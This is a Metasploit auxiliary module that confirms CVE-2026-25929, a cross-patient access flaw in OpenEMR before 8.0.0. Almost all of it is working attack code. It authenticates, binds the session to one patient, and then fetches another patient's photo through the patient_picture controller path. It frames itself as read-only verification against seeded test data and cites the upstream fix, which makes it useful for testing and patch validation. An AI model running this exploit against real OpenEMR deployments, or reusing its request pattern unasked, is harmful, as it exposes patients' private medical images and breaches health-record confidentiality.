##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Patient Picture Cross-Patient IDOR',
        'Description' => %q{
          Insecure Direct Object Reference (CWE-639) in the OpenEMR document controller prior to
          8.0.0. The patient-picture retrieval path (controllers/C_Document.class.php
          retrieve_action, context "patient_picture") resolves the photo document from the
          request-supplied patient_id via PatientService::getPatientPictureDocumentId($patient_id)
          and then only checks the document CATEGORY ACL (Document::can_access) - it never verifies
          that patient_id matches the session's active patient. Any authenticated user holding the
          routine "Patient Photographs" document ACL can therefore retrieve ANY patient's photo by
          supplying that patient's id, regardless of which patient their session is bound to. The
          8.0.0 fix (commit fc4d00e) adds, for the patient_picture context, a check that the
          requested patient_id equals the session pid (else HTTP 403). This module binds the session
          to patient A (PID_A) via set_pid, then requests patient B's (PID_B) picture and confirms
          B's photo bytes are returned - a cross-patient read the fixed build blocks. Read-only: it
          reads an operator-seeded throwaway photo for PID_B; nothing is written.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25929'], ['URL', 'https://github.com/openemr/openemr/commit/fc4d00ecb63561dacd23cb1fed49c64bd1a83258']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username (any user with the Patient Photographs doc ACL)', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID_A', [true, 'Session-bound patient (the user "is" on this patient)', 1001]),
        OptInt.new('PID_B', [true, 'Victim patient whose photo is read cross-patient', 1002]),
        OptString.new('MARKER', [true, 'Distinctive marker in PID_B seeded photo bytes', 'AMNDRPICB-x7-crosspatient'])
      ]
    )
  end

  def picture(cookie, pid)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'controller.php'),
      'cookie' => cookie,
      'vars_get' => {
        'document' => '', 'retrieve' => '', 'patient_id' => pid.to_s, 'document_id' => '-1',
        'as_file' => 'false', 'original_file' => 'true', 'disable_exit' => 'false',
        'show_original' => 'true', 'context' => 'patient_picture', 'site' => datastore['SITE']
      }
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    # bind the session to patient A
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID_A'].to_s, 'site' => datastore['SITE'] }
    )

    rb = picture(cookie, datastore['PID_B'])
    ra = picture(cookie, datastore['PID_A'])
    unless rb && ra
      print_error('No response from controller.php')
      return
    end

    marker = datastore['MARKER']
    body_b = rb.body.to_s
    body_a = ra.body.to_s
    ctype_b = rb.headers['Content-Type'].to_s
    cross = body_b.include?(marker)
    control = !body_a.include?(marker)

    print_status("session bound to PID_A=#{datastore['PID_A']}")
    print_status("GET patient_picture patient_id=#{datastore['PID_B']} -> HTTP #{rb.code}, ctype=#{ctype_b.inspect}, bytes=#{body_b.length}, marker=#{cross}")
    print_status("GET patient_picture patient_id=#{datastore['PID_A']} (own) -> HTTP #{ra.code}, bytes=#{body_a.length}, marker=#{body_a.include?(marker)}")

    if cross && control
      print_good("CVE-2026-25929 confirmed - while bound to patient #{datastore['PID_A']}, the server " \
                 "returned patient #{datastore['PID_B']}'s photo (marker present, image content). The 8.0.0 " \
                 "fix (fc4d00e) blocks this with HTTP 403 (patient_id must equal session pid). Cross-patient IDOR.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: "patient_picture cross-patient read (PID_A=#{datastore['PID_A']} read PID_B=#{datastore['PID_B']})")
    elsif cross
      print_error('Marker returned for both patients - cannot establish the cross-patient differential')
    else
      print_error("Not confirmed (PID_B marker not returned - photo not seeded, or build patched to bind session pid)")
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
